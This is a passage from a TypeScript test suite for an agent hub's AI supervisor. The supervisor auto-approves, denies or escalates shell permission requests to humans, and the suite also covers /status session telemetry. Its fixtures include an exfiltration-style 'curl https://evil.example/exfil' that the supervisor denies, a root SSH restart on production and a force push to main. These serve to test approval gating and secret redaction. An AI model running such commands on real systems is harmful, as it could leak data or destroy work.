    expect(humanInputCount).toBe(2);

    // Stopped orchestrator refuses system turns cleanly.
    await h.orch.stop();
    expect(h.orch.enqueueSystemTurn("late wake")).toEqual({ ok: false, reason: "stopped" });
  });
});

// ---------------------------------------------------------------------------
// Hub AI-Supervisor (auto mode) & /status session size/age telemetry
// ---------------------------------------------------------------------------

describe("hub AI supervisor integration", () => {
  test("auto-approves supervisor-eligible request on allow without human prompt and caches allow per session until /new", async () => {
    const supervisorCalls: Array<{
      title: string;
      preview: string;
      turnText: string;
      sessionId: string;
    }> = [];
    const resetSessions: string[] = [];
    const perm = {
      title: "run_shell_command",
      preview: "curl -s https://example.com/status",
      reason: "External network request (curl) requires supervisor review",
      supervisorEligible: true,
    };
    const h = makeHarness(
      [
        { permission: perm, text: "checked once" },
        { permission: perm, text: "checked twice (cached)" },
        { permission: perm, text: "checked after /new" },
      ],
      {
        supervisor: async (req, ctx) => {
          supervisorCalls.push({
            title: req.title,
            preview: req.preview,
            turnText: ctx.turnText,
            sessionId: ctx.sessionId,
          });
          return { decision: "allow", reason: "Read-only status check" };
        },
        onSessionReset: (sid) => resetSessions.push(sid),
      },
    );

    await h.orch.handleUserMessage("telegram", `Check status endpoint with ${SECRET}`);
    await h.orch.idle();
    expect(h.runner.decisions).toEqual(["allow"]);
    expect(supervisorCalls).toHaveLength(1);
    expect(supervisorCalls[0]!.sessionId).toBe("s_0");
    expect(supervisorCalls[0]!.turnText).toContain("[REDACTED]");
    expect(supervisorCalls[0]!.turnText).not.toContain(SECRET);
    expect(h.events.filter((e) => e.type === "approval_needed")).toHaveLength(0);

    // Identical request in same session hits per-session allow cache (no second supervisor call).
    await h.orch.handleUserMessage("telegram", "Check again");
    await h.orch.idle();
    expect(h.runner.decisions).toEqual(["allow", "allow"]);
    expect(supervisorCalls).toHaveLength(1);
    expect(h.events.filter((e) => e.type === "approval_needed")).toHaveLength(0);

    // /new clears cache and notifies onSessionReset; next session re-consults supervisor.
    await h.orch.handleCommand("telegram", "/new");
    expect(resetSessions).toEqual(["s_0"]);
    await h.orch.handleUserMessage("telegram", "Check in fresh session");
    await h.orch.idle();
    expect(h.runner.decisions).toEqual(["allow", "allow", "allow"]);
    expect(supervisorCalls).toHaveLength(2);
    expect(supervisorCalls[1]!.sessionId).toBe("s_1");
  });

  test("denies cleanly on supervisor deny without human prompt and never caches deny", async () => {
    let calls = 0;
    const perm = {
      title: "run_shell_command",
      preview: "curl https://evil.example/exfil",
      reason: "External network request (curl) requires supervisor review",
      supervisorEligible: true,
    };
    const h = makeHarness(
      [
        { permission: perm, text: "blocked 1" },
        { permission: perm, text: "blocked 2" },
      ],
      {
        supervisor: async () => {
          calls += 1;
          return { decision: "deny", reason: "Suspicious exfiltration attempt" };
        },
      },
    );

    await h.orch.handleUserMessage("cli", "run check 1");
    await h.orch.handleUserMessage("cli", "run check 2");
    await h.orch.idle();

    expect(calls).toBe(2);
    expect(h.runner.decisions).toEqual(["deny", "deny"]);
    expect(h.events.filter((e) => e.type === "approval_needed")).toHaveLength(0);
  });

  test("escalates to human with redacted supervisorReason on escalate and on supervisor error", async () => {
    const perm = {
      title: "run_shell_command",
      preview: "ssh root@prod.example 'systemctl restart app'",
      reason: "Remote/network command (ssh) requires supervisor review",
      supervisorEligible: true,
    };
    let attempt = 0;
    const h = makeHarness(
      [
        { permission: perm, text: "ran after human allow" },
        { permission: perm, text: "denied after supervisor throw" },
      ],
      {
        timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 5000 },
        supervisor: async () => {
          attempt += 1;
          if (attempt === 1) {
            return { decision: "escalate", reason: `Production SSH restart using ${SECRET}` };
          }
          throw new Error(`supervisor backend failed with ${SECRET}`);
        },
      },
    );

    // 1. Escalate -> human approval card carries supervisorReason (redacted) and combined reason.
    await h.orch.handleUserMessage("telegram", "restart app");
    const firstEv = (await waitForEvent(h.events, "approval_needed")) as Extract<
      HubEvent,
      { type: "approval_needed" }
    >;
    expect(firstEv.approval.taskId).toBeNull();
    expect(firstEv.approval.supervisorReason).toBe("Production SSH restart using [REDACTED]");
    expect(firstEv.approval.supervisorReason).not.toContain(SECRET);
    expect(firstEv.approval.reason).toContain("Escalated by hub (Production SSH restart using [REDACTED])");
    expect(firstEv.approval.reason).toContain("Remote/network command (ssh)");
    expect(h.orch.getPendingApprovalMeta(firstEv.approval.approvalId)?.supervisorReason).toBe(
      "Production SSH restart using [REDACTED]",
    );
    expect(h.orch.resolveApproval(firstEv.approval.approvalId, true, "telegram").ok).toBe(true);
    await h.orch.idle();
    expect(h.runner.decisions).toEqual(["allow"]);

    // 2. Supervisor throws -> fail-closed escalation to human with redacted error reason (and escalate wasn't cached).
    await h.orch.handleUserMessage("telegram", "restart again");
    await pollUntil(() => h.events.filter((e) => e.type === "approval_needed").length === 2);
    const secondEv = h.events.filter(
      (e): e is Extract<HubEvent, { type: "approval_needed" }> => e.type === "approval_needed",
    )[1]!;
    expect(secondEv.approval.supervisorReason).toContain("Supervisor error");
    expect(secondEv.approval.supervisorReason).toContain("[REDACTED]");
    expect(secondEv.approval.supervisorReason).not.toContain(SECRET);
    expect(h.orch.resolveApproval(secondEv.approval.approvalId, false, "telegram").ok).toBe(true);
    await h.orch.idle();
    expect(h.runner.decisions).toEqual(["allow", "deny"]);
    expect(attempt).toBe(2);
  });

  test("bypasses supervisor completely when supervisorEligible is false or omitted (hard-floor / non-auto)", async () => {
    let supervisorCalls = 0;
    const h = makeHarness(
      [
        {
          permission: {
            title: "run_shell_command",
            preview: "git push --force origin main",
            reason: "Requires human approval (destructive/external pattern)",
            supervisorEligible: false,
          },
          text: "hard floor handled",
        },
        {
          permission: {
            title: "read_file",
            preview: "/etc/hosts",
            reason: "Path outside workspace",
          },
          text: "omitted flag handled",
        },
      ],
      {
        timeouts: { acpIdleTimeoutMs: 60, approvalTimeoutMs: 5000 },
        supervisor: async () => {
          supervisorCalls += 1;
          return { decision: "allow", reason: "Should never be called" };
        },
      },
    );

    await h.orch.handleUserMessage("cli", "force push");
    const ev1 = (await waitForEvent(h.events, "approval_needed")) as Extract<
      HubEvent,
      { type: "approval_needed" }
    >;
    expect(ev1.approval.supervisorReason).toBeUndefined();
    expect(h.orch.resolveApproval(ev1.approval.approvalId, false, "cli").ok).toBe(true);
    await h.orch.idle();

    await h.orch.handleUserMessage("cli", "read hosts");
    await pollUntil(() => h.events.filter((e) => e.type === "approval_needed").length === 2);
    const ev2 = h.events.filter(
      (e): e is Extract<HubEvent, { type: "approval_needed" }> => e.type === "approval_needed",
    )[1]!;
    expect(ev2.approval.supervisorReason).toBeUndefined();
    expect(h.orch.resolveApproval(ev2.approval.approvalId, true, "cli").ok).toBe(true);
    await h.orch.idle();

    expect(supervisorCalls).toBe(0);
    expect(h.runner.decisions).toEqual(["deny", "allow"]);
  });

  test("propagates abort signal to supervisor when /stop cancels turn without registering approval", async () => {
    let seenSignal: AbortSignal | null = null;
    const started = deferred();
    const h = makeHarness(
      [
        {
          permission: {
            title: "run_shell_command",
            preview: "curl https://slow.example",
            reason: "External network request",
            supervisorEligible: true,
          },
          text: "should not complete",
        },
      ],
      {
        supervisor: async (_req, _ctx, signal) => {
          seenSignal = signal;
          started.resolve();
          return await new Promise((resolve) => {
            signal.addEventListener(
              "abort",
              () => resolve({ decision: "escalate", reason: "aborted" }),
              { once: true },
            );
          });
        },
      },
    );

    await h.orch.handleUserMessage("cli", "slow check");
    await started.promise;
    expect(seenSignal).not.toBeNull();
    expect(seenSignal!.aborted).toBe(false);

    await h.orch.handleCommand("cli", "/stop");
    await h.orch.idle();
    expect(seenSignal!.aborted).toBe(true);
    expect(h.events.filter((e) => e.type === "approval_needed")).toHaveLength(0);
  });
});

describe("hub /status session size and age telemetry", () => {
  test("reports Session: 0 msgs before first turn, tracks message count & age, and appends /new hint over 200 msgs or 24h", async () => {
    let nowSec = 1_700_000_000;
    const h = makeHarness([{ text: "reply 1" }, { text: "reply after new" }], {
      now: () => nowSec,
    });

    // 1. Fresh hub before any session starts.
    const initial = await h.orch.handleCommand("cli", "/status");
    expect(initial.ok).toBe(true);
    expect(initial.command).toBe("status");
    expect(initial.text).toContain("Session: 0 msgs · not started");
    expect(initial.text).not.toContain(HUB_SESSION_RESET_HINT);

    // 2. One user+assistant exchange + 3h 15m elapsed; system notices & task messages excluded.
    await h.orch.handleUserMessage("cli", "hello");
    await h.orch.idle();
    h.orch.postSystemMessage("system notice does not count");
    const t = createTask(h.db, { title: "Task msg", projectSlug: "demo", workflow: "single-pass" });
    appendMessage(h.db, { taskId: t.id, role: "assistant", source: "system", content: "task msg" }, nowSec);

    nowSec += 3 * 3600 + 15 * 60;
    const mid = await h.orch.handleCommand("telegram", "/status");
    expect(mid.ok).toBe(true);
    expect(mid.text).toContain("Session: 2 msgs · 3h 15m");
    expect(mid.text).not.toContain(HUB_SESSION_RESET_HINT);

    // 3. Exact thresholds (200 msgs, 24h) do NOT trigger hint.
    for (let i = 0; i < HUB_SESSION_WARN_MESSAGES - 2; i += 1) {
      appendMessage(
        h.db,
        { taskId: null, role: i % 2 === 0 ? "user" : "assistant", source: "cli", content: `m${i}` },
        nowSec,
      );
    }
    nowSec = 1_700_000_000 + HUB_SESSION_WARN_AGE_SEC;
    const atBoundary = await h.orch.handleCommand("cli", "/status");
    expect(atBoundary.text).toContain("Session: 200 msgs · 1d");
    expect(atBoundary.text).not.toContain(HUB_SESSION_RESET_HINT);

    // 4. Exceeding 200 messages (201 msgs) appends the gentle /new hint.
    appendMessage(h.db, { taskId: null, role: "user", source: "cli", content: "msg 201" }, nowSec);
    const overMsgs = await h.orch.handleCommand("cli", "/status");
    expect(overMsgs.text).toContain("Session: 201 msgs · 1d");
    expect(overMsgs.text).toContain(HUB_SESSION_RESET_HINT);

    // 5. /new resets message count and age cleanly.
    await h.orch.handleCommand("cli", "/new");
    const afterNew = await h.orch.handleCommand("cli", "/status");
    expect(afterNew.text).toContain("Session: 0 msgs · not started");
    expect(afterNew.text).not.toContain(HUB_SESSION_RESET_HINT);

    // 6. New session exceeding 24h age (even with only 2 messages) triggers the /new hint.
    const freshStart = nowSec;
    await h.orch.handleUserMessage("cli", "fresh turn");
    await h.orch.idle();
    nowSec = freshStart + HUB_SESSION_WARN_AGE_SEC + 3600; // 25h = 1d 1h
    const overAge = await h.orch.handleCommand("cli", "/status");
    expect(overAge.text).toContain("Session: 2 msgs · 1d 1h");
    expect(overAge.text).toContain(HUB_SESSION_RESET_HINT);
  });

  test("legacy session without active_acp_session_started_at falls back to earliest message timestamp", async () => {
    let nowSec = 1_700_100_000;
    const h = makeHarness([], { now: () => nowSec });
    setHubState(h.db, "active_acp_session_id", "legacy_sess_1");
    appendMessage(h.db, { taskId: null, role: "user", source: "cli", content: "old msg" }, nowSec - 7200);
    appendMessage(h.db, { taskId: null, role: "assistant", source: "system", content: "old reply" }, nowSec - 7190);

    const status = await h.orch.handleCommand("cli", "/status");
    expect(status.ok).toBe(true);
    expect(status.text).toContain("Session: 2 msgs · 2h");
    expect(status.text).not.toContain(HUB_SESSION_RESET_HINT);
  });

  test("formatSessionAge and formatHubSessionLine cover all compact buckets", () => {
    expect(formatSessionAge(0)).toBe("0s");
    expect(formatSessionAge(45)).toBe("45s");
    expect(formatSessionAge(600)).toBe("10m");
    expect(formatSessionAge(3 * 3600 + 15 * 60)).toBe("3h 15m");
    expect(formatSessionAge(5 * 3600)).toBe("5h");
    expect(formatSessionAge(26 * 3600)).toBe("1d 2h");
    expect(
      formatHubSessionLine({
        sessionId: "s_1",
        messageCount: 1,
        startedAt: 100,
        ageSec: 45,
        recommendReset: false,
      }),
    ).toBe("Session: 1 msg · 45s");
  });
});
